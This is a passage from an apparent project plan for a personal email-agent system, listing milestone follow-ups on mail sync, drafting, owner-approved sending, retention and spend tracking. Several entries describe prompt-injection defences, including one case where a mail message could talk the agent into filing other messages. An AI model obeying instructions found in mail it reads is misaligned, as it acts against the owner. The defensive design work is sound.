  that changes something, and files are each left as a decision of their own. WhatsApp
  needs a webhook, which would be the first public surface of the whole system and gets
  its own ADR.
- **Approving a send from the telephone.** Today a channel announces and every decision
  goes through the gateway. Letting a channel approve means whoever holds that channel
  can make a mail of the owner's go out, so it stays a terminal command until he decides
  otherwise.
- **More to say than mail.** ~~A fact a day~~ **BUILT** as three a day, each stated by
  three independent sources or not told ([FACTS.md](FACTS.md)); measuring its checker on
  a labelled set is still to do. ~~Then the news of the day from a fixed list of the
  owner's own sources~~ **BUILT** ([NEWS.md](NEWS.md)): the outlets' own headlines, the
  stories most of them report, and who reports each; measuring its grouper is still to
  do. ~~Then the markets~~ **BUILT** ([MARKETS.md](MARKETS.md)): the closes of the day
  before with no model in it, each official or checked against a second source; the FTSE
  100 waits for one. Then what to eat and train. Each is a producer with its
  own schedule, its own budget and its own evaluation, and every one of them leaves
  through this channel. The honest part of the news one is not fetching it but saying
  where each line came from and what is not confirmed; the honest part of the fact a day
  is finding it in three independent places or not sending it.
- ~~**What each agent costs, by the day and by the month.**~~ **BUILT** as `af spend`
  ([SPEND.md](SPEND.md)): the daily and monthly totals and the breakdown by agent, read
  back from the steps every model call already wrote. No table of totals and no
  migration, because a stored total is a second place that can disagree with the steps.
  Small amounts are written out in full rather than rounded to two places, since a
  morning of the mail sorter costs a few ten-thousandths of a dollar. What a run's budget
  allows and what a month has cost still know nothing of each other; joining them is its
  own decision, recorded at the end of SPEND.md.

**M8, reviewed on 2026-12-22**, before the channel leaves shadow mode and before
anything is built on the bill. What the review found and changed:

- The Telegram request had never been read by Telegram, and it carried a `parse_mode`
  of null and an option Telegram no longer documents. It now carries only what the
  documentation names ([MESSAGING.md](MESSAGING.md)).
- A send that left and was never answered was recorded as `unreachable`, which says
  nothing was carried. It is `outcome_unknown` now, and so are a success that cannot be
  read and a provider that broke while answering. A token that cannot be put in an
  address is a refusal in words and no longer an unhandled error.
- An attempt written off as not known while it was still out is put right by the
  attempt itself when it comes back.
- The log redactor did not know the shape of a Telegram token. Only httpx's silence,
  which was put there for noise, kept the token out of the logs. Now there are two lines.
- The parts of one bill were read one statement at a time, so a call recorded meanwhile
  could be in one figure and missing from another, which the code said could not
  happen. They are read in one snapshot now, and a period has a ceiling, because the day
  is the worker's clock and the stamps are the database's ([SPEND.md](SPEND.md)).
- Every amount of one bill is written to the same number of places and under the others.
  The bill says under every answer that it is not the provider's invoice, and why.
- Two modules of messages were missing from the list of what a workflow shares with its
  process. A test now holds that list to the files that exist.

- A test listed Temporal's schedules the instant after making one and compared at
  once. Temporal answers a listing from its visibility store, which hears of a schedule a
  moment later, so the test failed now and then with nothing wrong. The tests of the
  sync already waited for the listing; four others did not. One wait is shared by all of
  them now (`schedules_settle`, in the workflow tests' harness).

Looked at and left as they are: the steps a bill is read from are never deleted by
retention, so an old month does not shrink; a run that was lost is closed without
writing a step, so nothing is counted twice; nothing in the stack sends telemetry that
could carry an address; and the token reaches the two workers and not the gateway.

### Follow-ups recorded while implementing

Work that belongs to a later milestone and was found while building an earlier one. Each is done
in the milestone named.

| Milestone | Follow-up | Found in |
| --- | --- | --- |
| M2 (done) | Fence tool outputs with `core/untrusted.py`, the same fence the context builder uses. If M2 already has its own wrapper, keep one. | M3 |
| M2 (done) | Once `runs` records the tainted flag (G7), add a constraint that an episode of a tainted run is untrusted ([MEMORY.md](MEMORY.md#provenance-and-trust), known limit). | M3 |
| M4a (done) | Drive `core.runtime` from the workflow: each transition's audit events and `steps` rows are written by an activity, and `runs.tainted` is set as soon as the state is tainted ([ORCHESTRATION.md](ORCHESTRATION.md)). | M2 |
| M4a (done) | Check the policy again inside the tool activity, just before the call, because the command has crossed the workflow boundary by then. | M2 |
| M4a (done) | Delegation: add the `Delegate` command of ADR 0001 as a child workflow. The result of a tainted child taints the run that reads it, and a brief written by a tainted run starts the child tainted (G7). | M2 |
| M5b | Pass the run's `tainted` flag to `MemoryWriter` for memory items, which the database cannot tie to a run. Moved from M4: nothing writes items until the email agent does. Episodes are written since M4a, with the flag. | M2 |
| M4a (done) | Worker settings: one Anthropic API key per space. | M2 |
| M5a-4a (done) | Start each space's MCP servers from its worker, with only that space's credentials in their environment, and build the worker's tool registry from them. Done for the mail server, which runs inside the worker and uses the access the worker holds (ADR 0003, amendment of 2026-12-08). | M2 |
| M4a (done) | Keep tool outputs that are too large out of the workflow history (ADR 0001, decision 5). Done by cutting each output to the tool's limit inside the activity; nothing is stored by reference (ADR 0001, amendments from M4a). | M2 |
| M4 (done 2026-12-02) | Run the live smoke test (`make llm-smoke`, or the "LLM smoke test" workflow) once an Anthropic key exists and record the result. It passed on the three models; the result is in [RUNTIME.md](RUNTIME.md#checked-against-the-real-api). | M2 |
| M5a-4a, M5a-4b and M5a-4d-1 (done for the seven mail tools) | Every MCP server must list each tool with exactly `input_model.model_json_schema()`, or the client refuses it at start-up. Tools that return mail content set `returns_untrusted`. The three tools that change a message and the one that writes a draft answer in this system's own words and do not. A tool that sends must do the same. | M2 |
| M4a (done) | Call memory and context from the activities: build `FastembedProvider` from `AF_EMBEDDING_MODELS_DIR`, build the context, append its `context_assembled` event, and taint the run when `contains_untrusted` is true. | M3 |
| M4a (done) | Mount only a space's own `spaces/<space>/` folder into its worker. The gateway mounts none. | M3 |
| M4a (done) | Remove the table-level `UPDATE` grants on `runs` and `approvals` that let a space role `LOCK TABLE` them. No app role can take a blocking lock on any table now, and a test checks it ([DATABASE.md](DATABASE.md), roles). | M1 review |
| M4b (done) | The gateway's side of an approval: record the decision with `approval_decide`, append who decided to the audit log in the same transaction, then send the signal. Repeating a decision must send the signal again. | M4a |
| M4b (done) | Pause: a run must stop at its next step when its agent or its space is paused, and no new run may begin. The state machine needs a way to end a run from outside for this (`AgentRuntime.interrupt`). | M4a |
| M5a-4d-1 (done, changed after the first real draft) | A tool that is not `idempotent` and can carry a key to its provider should do so, so that an interrupted call can be resolved instead of ending as `outcome_unknown` (G12). The three tools of M5a-4b are idempotent, so an interrupted call of theirs is made again. This is for `mail.create_draft`. Done: the tool is idempotent by what it is asked for. The same text in answer to the same message is one draft, what is about to be done is written down before Gmail is asked, and a call that follows one which was cut off looks for the draft before it makes one ([MAIL_TOOLS.md](MAIL_TOOLS.md#a-draft-in-a-gmail-mailbox-outside-shadow-mode)). Seen on the real mailbox on 2026-12-09: Gmail does not find a draft by the `Message-ID` it was handed. The draft is now looked for by its thread, the message it answers and its text, and the real mailbox found it that way the same evening. | M4a |
| M7-4 (done) | Durability test with a killed worker (SPEC 6): kill between the tool's answer and the activity's end, restart, and check the effect happened once. The journal it exercises is tested in M4a by calling the activity again. Done with a worker process that is killed with SIGKILL, at that moment and at the one before anything is recorded ([DURABILITY.md](DURABILITY.md)). | M4a |
| M7-1 (done) | Retention: clear `tool_effects.output` and `runs.result` after 30 days, like message bodies. Both can hold text that came from email. Done, and wider than asked: the brief of a task (`tasks.input`) holds the whole message a triage or a job reading was given, and nothing cleared it. One function clears those three, the drafted texts, decided approvals' arguments and the episodes of tainted runs, and the retention role can do nothing but call it ([RETENTION.md](RETENTION.md)). | M4a |
| M7-4 (done) | Close runs whose workflow was ended from outside Temporal's normal path (terminated), which today stay as `running`. Done: each worker asks Temporal about its space's open runs every ten minutes and closes the ones whose workflow is over or unknown ([DURABILITY.md](DURABILITY.md#runs-whose-workflow-is-gone)). | M4a |
| Later | Pin the Temporal test servers the tests download, or build them into a test image. Not done in M7: which version is downloaded could not be checked where this was built. | M4a |
| Later | One zone in one place. `Europe/London` is now written in four files (the facts use the channel's): `core/mail/digest.py`, `core/jobs/report.py`, `apps/shared/messaging.py` and `core/spend/models.py`. They agree today, and the day one of them is changed on its own, a bill and a brief will disagree about which day a cost landed on. Not done with the bill, to keep a change of what the system means by a day out of a pull request about money. | M8 (spend) |
| First deployment | Cap the size of a request body at Caddy, in front of the gateway. The gateway reads a body before it knows who is calling ([GATEWAY.md](GATEWAY.md#limits)). There is no Caddy until something is deployed; the gateway answers the machine itself only ([SECURITY.md](SECURITY.md#6-someone-reaches-the-stack-from-the-same-machine)). | M4b |
| M7-5 (done) | RUNBOOK: how to pause, what a pause does not stop, and stopping a worker container to cut a call in flight ([RUNBOOK.md](RUNBOOK.md#stop-the-agents-now)). | M4b |
| M7-5 (written down) | From the first deploy on, a change to the workflow's code needs a version marker (`workflow.patched`) so that runs under way replay. Until then no run exists anywhere and the workflow is changed freely, as M4b did. The system now runs on the owner's machine, so this applies: [RUNBOOK.md](RUNBOOK.md#updating-the-code) says to let runs end before such an update, and a change that cannot wait carries the marker. | M4b |
| M5a-2 (done) | When Google refuses a stored token, set `mailbox_credentials.refused_at`, stop syncing that mailbox and say so. Never retry a refused token in a loop ([MAIL_SYNC.md](MAIL_SYNC.md#when-google-refuses-the-stored-token)). | M5a-1 |
| M5a-2 (done) | Show the owner which mailboxes are authorised and which need authorising again. Done with `GET /mailboxes` and `af mailboxes`: the gateway asks the space's worker and still has no grant on `mailbox_credentials`. | M5a-1 |
| M5a-3 (done) | Give iCloud mailboxes a sync schedule too: add the provider to `SYNCED_PROVIDERS` in `apps/worker/mail_sync.py` once its adapter exists. | M5a-2 |
| M5a, after the first real iCloud check (done 2026-12-08, closed 2026-12-22) | Record what Apple's server says it can do after a login (`af mailbox check` prints it) in [MAIL_SYNC.md](MAIL_SYNC.md#what-the-first-real-icloud-sync-showed-2026-12-08) and ADR 0006, as ADR 0006 asks. Note what it answers to a wrong password and how it marks the folder of sent mail, and correct `tests/fixtures/imap_fake.py` where the real server differs. Done: the capabilities are recorded, the folder of sent mail is marked by the server, and the project's own IMAP server now announces what Apple announces. What Apple answers to a wrong password was seen on 2026-12-22, when the owner changed his Apple ID password and Apple revoked the app-specific password with it: `AUTHENTICATIONFAILED`, tagged, on the `LOGIN` itself ([MAIL_SYNC.md](MAIL_SYNC.md#what-a-refused-icloud-password-looks-like-2026-12-22)). The sync stopped at `credential_refused` and tried nothing again until a check went through, which is what kept a wrong password from being offered to Apple in a loop. | M5a-3 |
| Decided by the owner on 2026-12-08 (done, M5a-4a) | The mail tools of an iCloud mailbox need its password too. ADR 0005 item 6 named the mail MCP server as its only holder. Since M5a-3 the space's worker holds it, because the sync runs there. Decided: the mail server runs inside the worker and uses the access the worker holds, so there is one holder (ADR 0003 and 0005, amendments of 2026-12-08). | M5a-3 |
| M5a, after the first real read (done 2026-12-08, one thing open) | Run the read check on each connected mailbox (`python -m apps.worker.mail_probe`, [MAIL_TOOLS.md](MAIL_TOOLS.md#a-check-the-owner-can-run)) and record what it shows: whether every message is read, and from plain text or from a web page. Done for fifty Gmail messages and ten iCloud ones: all sixty were read ([MAIL_TOOLS.md](MAIL_TOOLS.md#what-the-first-real-read-showed-2026-12-08)). Still open: a real message with a file. None of the sixty had one. | M5a-4a |
| M5b-1 (reading done). Changes: M7, if Apple minds | The triage reads a batch of an iCloud mailbox's messages over one connection. The changes that follow a verdict (M5b-2) still log in once each, up to three times for a message, and only outside shadow mode. Was: Reading an iCloud message through `mail.get_message` costs a login, and so does each change: three more for a message that is labelled, marked as read and archived. The triage does this for every new message: have it keep one connection open for a run of them, and see how Apple takes several logins in a row. | M5a-4a, M5a-4c |
| M5b or later, if needed | `mail.search` looks at the copy only: 30 days before the mailbox was connected and everything since. Searching the whole mailbox at the provider is not built. | M5a-4a |
| M5b | `mail.list_labels` lists the server's marks for an iCloud mailbox, and `mail.search` finds by them. Neither knows the labels this system gave an iCloud message: those are in the record of what the tools did (`mail_actions`), which is what archiving reads. Listing and finding by them belongs with the store of what the triage decided. | M5a-4c |
| Closed 2026-12-09 | Whether iCloud keeps custom keywords (`PERMANENTFLAGS`) was to be measured. It is not needed: the tools set no keyword, and a label is kept in the database (ADR 0006, amendment of 2026-12-09). | M5a-3 |
| Later, if it is seen | An archive on iCloud that is cut off between its steps loses nothing, and can leave the message twice, or marked for deletion in the inbox with its copy in the folder ([MAIL_TOOLS.md](MAIL_TOOLS.md#things-to-know)). Looking for the copy by `Message-ID` before copying again would close that. | M5a-4c |
| M5b-4 (done: `af mail shadow`, and the counts in `af digest`) | Show the owner what the tools recorded in shadow mode (`mail_actions`), in the digest and with a command. Nothing reads these rows yet, and they are what the decision to switch shadow mode off rests on ([MAIL_TOOLS.md](MAIL_TOOLS.md#what-is-recorded)). The same for the replies that were drafted (`mail_drafts`), with their text: the owner has to be able to read what an agent would have written. G7 proposed marking a draft an agent wrote with the label `AF/draft` in the mailbox as well. That is not done: the record tells them apart, and the mailbox does not. Decide with the digest whether it should. | M5a-4b, M5a-4d-1 |
| Before a run drafts on real mail (done 2026-12-09 for the personal Gmail mailbox) | Write one draft into a real Gmail mailbox, on purpose and with the owner looking, with the check built for it (`python -m apps.worker.mail_probe <mailbox> --draft`, [MAIL_TOOLS.md](MAIL_TOOLS.md#trying-the-tool-that-writes-a-draft)). Record whether Gmail took the request, whether the draft shows in the conversation of the message it answers, and whether it is found again. Done: Gmail took the request, and one request made the draft ([MAIL_TOOLS.md](MAIL_TOOLS.md#what-the-first-real-draft-showed-2026-12-09)). It was not found again by its `Message-ID`, and the way of looking was changed. Run again after that, the check found the draft, and the mailbox shows it once, inside the conversation of the message it answers. The same check is to be run on any Gmail mailbox that is connected later, before shadow mode is switched off for it. | M5a-4d-1 |
| M5a-4d-2 (done, seen on the real mailbox on 2026-12-10) | `mail.create_draft` for an iCloud mailbox: put the reply into the folder the server marks as its drafts (`APPEND`, with the `\Draft` flag). The tools had sent no `APPEND` before, so the list of commands they may send grew by one, on purpose. Done: one message is appended to the folder for drafts and to no other, and a draft is found again by its `Message-ID` with a search of that folder ([MAIL_TOOLS.md](MAIL_TOOLS.md#a-draft-in-an-icloud-mailbox-outside-shadow-mode)). First tried on the real iCloud mailbox on 2026-12-10: the tool logged in, found no folder marked for drafts and refused, and no draft was written. Since then the owner can name the folder (`drafts_folder`), and `af mailbox check` says where drafts go. To be seen: the check with `--draft` once a folder is known, and whether Apple's mail apps show the draft as one that can be changed and sent. | M5a-4d-1 |
| M5a-4d-3. Decided by the owner on 2026-12-09 | The owner wants the agent to send mail, and only with his approval of each message: nothing leaves a mailbox that he has not said yes to. So `mail.send_draft` is built as SPEC 5.1 says: `irreversible`, never registered until the owner switches it on, and behind an approval every time. What the approval has to do beyond today's: show the owner the recipient and the whole text, and be tied to exactly that draft and that text, so that what is sent is what he read ([MAIL_TOOLS.md](MAIL_TOOLS.md#what-a-message-could-talk-an-agent-into)). A tainted run is denied a tool with an external effect whatever it declares (G7), so who asks for the send has to be decided too. Sending from an iCloud mailbox needs SMTP, which nothing here speaks yet. SPEC 5.1 says the email agent is not given this tool in v1. **Decided by the owner on 2026-12-10, and built for Gmail:** no agent asks for a send. An agent drafts, and the owner sends, with a command that shows him the recipient and the whole text and sends that draft when he types the word (`af mail send`, [MAIL_SENDING.md](MAIL_SENDING.md)). So sending is not a tool at all, which is stricter than SPEC 5.1 and 4.6: there is no `mail.send_draft` for any agent to declare, and no row in `approvals`, which belong to a run's tool call. The owner's word is tied to the draft by a seal over everything a recipient gets, and the mailbox has to hold the draft still as it was written. A send is written down before the mailbox is asked, and one that was cut off is never tried again by anything but the owner in his mail program. Off for every mailbox until the owner writes `sending: true`. Seen on the real Gmail mailbox on 2026-12-10 ([MAIL_SENDING.md](MAIL_SENDING.md#what-the-first-real-sends-showed-2026-12-10)). | Owner, M5a-4d-1 |
| M5a-4d-4 (done, seen on the real mailbox on 2026-12-10) | The owner's send for an iCloud mailbox: SMTP with the app-specific password the worker already holds, then a copy into the folder of sent mail and the draft out of the drafts, as a mail program does it. Done: the reply goes out through `smtp.mail.me.com` on an encrypted connection, to one recipient named in the conversation with the server. What goes out is the reply as it was shown, and the mailbox is only asked whether it still holds the same. A refusal is certain up to the moment the whole message was handed over. The draft is taken out only once the message is in sent mail, by its own number, and tidying that fails leaves the send recorded as sent ([MAIL_SENDING.md](MAIL_SENDING.md#what-an-icloud-mailbox-is-asked)). SMTP is spoken by the standard library, so there is no new dependency (ADR 0006, amendment of 2026-12-10). The first real send went through, and so did the first real draft, once its folder was named. | M5a-4d-3, M5a-4d-2 |
| Later, if it is wanted | Approving a send from a phone. The gateway is reachable on the private network only, and the command runs in a terminal. A channel such as WhatsApp (SPEC 4.6) would carry the same two steps: show a draft under its seal, and ask for the send under that seal. Until then a draft can be sent by hand from any mail program, since it is a real draft in the mailbox. | M5a-4d-3 |
| Later, if it is seen | A draft is shown from the copy of the mailbox, so it can be sent from here only while the copy holds the message it answers. The copy of an iCloud mailbox lets go of a message once it is archived. Such a draft is listed as one that can no longer be shown, and the owner sends it from his mail program. Keeping who a draft goes to and what it is called with the draft would lift that. | M5a-4d-3 |
| M5b | A message is answered while the copy holds it, and the copy of an iCloud mailbox lets go of a message once it is archived. A triage that files a message and drafts a reply to it has to draft first, or the tools no longer find the message ([MAIL_TOOLS.md](MAIL_TOOLS.md#things-to-know)). | M5a-4d-1 |
| Later, if it is seen | Two calls for the same draft at the same moment can each make it. After a call that was cut off, a reply that joined no thread is not found again, and neither is a draft whose text the owner changed. Each leaves the same draft twice and sends nothing. A lock on the draft's row for the length of the call would close the first. | M5a-4d-1 |
| M5b-1 (done) | Decided: the agent that reads mail holds no tool. Code hands it one message and stores its typed verdict for that message ([MAIL_TRIAGE.md](MAIL_TRIAGE.md#what-a-message-can-and-cannot-do)). The verdict's category is one of the space's own, checked by code, so a label made from it in M5b-2 is one of a fixed few. Was: Decide who applies a triage's verdict. A tainted run may call the three tools that change a message, so a message that talks the model into it could have other messages of the mailbox filed ([MAIL_TOOLS.md](MAIL_TOOLS.md#what-a-message-could-talk-an-agent-into)). If the agent gives its verdict as a typed object and code applies it to the one message the agent was given, that way is closed. Decide also whether an agent's labels are limited to the space's categories: `label_prefixes` are beginnings, and a tool makes a label that is missing. | M5a-4b |
| Done 2026-12-09 for the two personal mailboxes | Make one change of each kind on a real message of a mailbox, on purpose and with the owner looking, with the check built for it ([MAIL_TOOLS.md](MAIL_TOOLS.md#trying-the-tools-that-change-a-message)). Done for a Gmail and an iCloud mailbox: both providers made all three changes, Apple confirmed the copy and its apps show the folder ([MAIL_TOOLS.md](MAIL_TOOLS.md#what-the-first-real-change-showed-2026-12-09)). The sync that followed said that the archived iCloud message is gone from the copy. The same check is to be run on any mailbox that is connected later, before shadow mode is switched off for it. | M5a-4b, M5a-4c |
| M7-5 (done, [RUNBOOK.md](RUNBOOK.md#the-icloud-app-specific-password)) | RUNBOOK: make, replace and withdraw the iCloud app-specific password (`account.apple.com`), and what to do after `PASSWORD REFUSED` (`af mailbox check`). | M5a-3 |
| Decided by the owner on 2026-12-08: build it (done, M5a-3b) | SPEC 3 asks for `CONDSTORE`/`MODSEQ` "if the server supports it", and the first real check showed that Apple's server has `CONDSTORE` and `QRESYNC`. M5a-3 was built before that was known and looked at the last 30 days again at each sync. An iCloud mailbox now follows the server's record of changes, and its copy keeps messages older than 30 days ([MAIL_SYNC.md](MAIL_SYNC.md#following-apples-record-of-changes)). The passes stay for a server without such a record. `QRESYNC` is not used: the count of a folder and a search by UID find a message that left with commands every server has. New mail is found by its UID in the same way, so only the flags of a kept message rest on the record. Seen against Apple's server the same evening: the copy made by passes was taken over, and new mail and mail that left were found ([MAIL_SYNC.md](MAIL_SYNC.md#what-following-apples-record-showed-2026-12-08)). Still to be seen there: a kept message read again because its flags changed. | M5a-3 |
| M5a, after the first real sync | Compare what Gmail really answers with what the fake in `tests/fixtures/gmail_fake.py` answers, by shape only and without keeping any content, and correct the fake where they differ. The plan asked for recorded fixtures. The fake was written from Google's reference because no mailbox was authorised yet. **Partly done on 2026-12-08:** the first real sync listed and read hundreds of real messages without a failed run, so the fake agrees with the real API for `getProfile`, `messages.list` and `messages.get`. The first copy then ended and a run that follows changes ended as `ok`, so `history.list` answers too. The same evening one run read twelve copied messages again, so the record also names messages that changed. Still open: what had changed about them, a deleted message, and the shape of the real record compared with the fake's ([MAIL_SYNC.md](MAIL_SYNC.md#not-verified)). | M5a-2 |
| M5b-4 (done) | `af digest` names them first, each with the command that puts it right. Was: The daily digest names any mailbox that needs authorising again, whose password was refused, or whose last good sync is older than a day. Until then this is only in `af mailboxes`, the audit log and the worker's log. | M5a-2 |
| Owner's decision | Retention: remove `mail_messages` rows that have been gone for 30 days. A worker cannot delete them. Not done in M7 on purpose: an archived message is gone in this sense, and the list of job applications shows the subject of each message from its row. Deleting them would empty those subjects a month after each archive ([RETENTION.md](RETENTION.md#what-is-kept-and-why)). | M5a-2 |
| M7-5 (done 2026-12-14, [SECURITY.md](SECURITY.md#2-a-secret-leaks)) | Go through the messages of the exceptions this code raises and check that none quotes content (a tool's output, a model's text, a piece of mail). Since M5a-2 a logged traceback shows no local variables and a database error no values, but a message is free text and no filter recognises content in it ([MAIL_SYNC.md](MAIL_SYNC.md#what-an-error-may-say)). Decide with the Sentry redaction of G11. | M5a-2 |
| First deployment | A server that is always on. On the owner's own machine the sync only runs while the machine is awake, and starts that fall into a suspension are dropped ([MAIL_SYNC.md](MAIL_SYNC.md#schedules)). | First real run |
| Later, if wanted | `af mailbox auth` on WSL could open the browser of Windows itself. Today it tells the owner to paste the address, which worked at the first try. Opening it needs a call into Windows that could not be tried where this was built. | First real run |
| M7-5 (done, [RUNBOOK.md](RUNBOOK.md#a-mailbox-stopped-working)) | RUNBOOK: what each outcome in `af mailboxes` means and what to do about it ([MAIL_SYNC.md](MAIL_SYNC.md#how-a-run-ends)), and that a change to `mailboxes.yaml` is picked up when the worker restarts. | M5a-2 |
| M7-5 (done, [RUNBOOK.md](RUNBOOK.md#the-mailbox-keys)) | RUNBOOK: back up the two `AF_KEK_*` keys, rotate one (`rewrap_credentials`), and authorise a mailbox again after a refused token. | M5a-1 |
| M7-5 (done) | Retention: delete `mailbox_auth_flows` rows that are used or expired. A worker cannot delete them. Done by the sweep, a day after the flow's end. | M5a-1 |
| M7-5 (done) | Let the retention job delete expired `memory_items`. They are already ignored by every search. | M3 |
| First deployment | Measure worker memory with the embedding model loaded, on the VPS. First measurement, on a GitHub runner in M4a: about 730 MiB per worker once it has built a context, against 67 MiB before. Two workers load the model twice; one shared embedding process or a smaller model would avoid that. | M3 |

Credentials I will need, by milestone (placeholders only until then): Anthropic API key (M2 live smoke test, M5b live evals); Google OAuth client per space (M5a); iCloud app-specific password (M5a, ideally used only on your machine); Doppler project and a Tailscale auth key for the VPS node (first deploy, after M7). I will name the exact secret when each is needed.

---

## 5. ADRs

All accepted 2026-11-23.

| ADR | Decision |
| --- | --- |
| [0001](adr/0001-temporal-usage-pattern.md) | Temporal usage: pure core state machine driven by workflows, activities for LLM and tool calls, idempotent side effects, one task queue per space. |
| [0002](adr/0002-rls-and-space-isolation.md) | Space isolation: one DB login role and one worker per space, RLS with `FORCE`, app roles never own tables. |
| [0003](adr/0003-mcp-integration-pattern.md) | MCP: per-space MCP servers over stdio owned by the worker; risk and limits defined in our registry, not trusted from the server. |
| [0004](adr/0004-embedding-provider.md) | Embeddings: local multilingual model via fastembed behind `EmbeddingProvider`; model id stored per vector. |
| [0005](adr/0005-secret-encryption.md) | Secrets: envelope encryption (AES-256-GCM) with per-space keys from the secret manager, AAD binding to space and record. |
| [0006](adr/0006-imap-library.md) | IMAP: `imapclient` in a worker thread inside activities; behaviour without `MOVE`/`CONDSTORE`. |
| [0007](adr/0007-private-network-and-oauth.md) | Gateway reachable only over Tailscale, behind Caddy TLS and per-space bearer tokens; Google OAuth by loopback flow from your machine, code exchanged inside the space's worker. |

---

## 6. Decisions (answered 2026-11-23)

| # | Question | Decision |
| --- | --- | --- |
| 1 | G1: Pydantic as the only third-party import in `core/`; Anthropic adapter in `integrations/llm/anthropic/`. | Accepted. |
| 2 | G4: iCloud classification in our DB; only `archive` moves to `AF/<category>`. | Accepted. |
| 3 | G5: one `agents/email/` folder with `spaces: [personal, synaption]`, instances `email.personal`, `email.synaption`. | Accepted. |
| 4 | G6: tracker as a deterministic workflow behind `tracker.*` MCP tools. | Accepted. |
| 5 | G9: consumer Gmail OAuth app publishing status. | Start in Testing. Before M5a, report Google's current policy for a single-user External app with `gmail.modify` in production status and recommend the option that avoids weekly re-auth. Reported 2026-12-07 in [GOOGLE_OAUTH.md](GOOGLE_OAUTH.md): a Personal project for the consumer mailbox and an Internal one for Workspace. Decided 2026-12-07: a Personal project for `personal_gmail`. The Synaption mailbox is not connected for now, so no Internal project is created yet. |
| 6 | G10: gateway authentication and exposure. | Both: per-space bearer tokens behind Caddy TLS, and reachable only over Tailscale. Nothing public in this phase. OAuth flow in ADR 0007. Future public webhooks get their own ADR. |
| 7 | G11: Langfuse Cloud or self-hosted. | Decide in M7 after M0's memory measurement; redaction on either way. |
| 8 | G17: formula validation with `formulas`, LibreOffice as fallback. | Accepted. |
| 9 | G18: split M5 into M5a and M5b. | Accepted. |
| 10 | G19: live evals on `main` and manual dispatch; recorded responses in PR CI. | Accepted. |
| 11 | G21: low-confidence triage is recorded only and listed under "needs review". | Accepted. |
| 12 | ADR 0004: local embedding model. | Accepted. |
| 13 | ADR 0006: `imapclient` instead of an async IMAP library. | Accepted (deviation from SPEC 3 wording approved). |
| - | G3: anchor audit chain heads outside the database. | Done in M7-3 ([AUDIT.md](AUDIT.md)). |

Next step: after this PR is merged, M0 starts on a new branch.
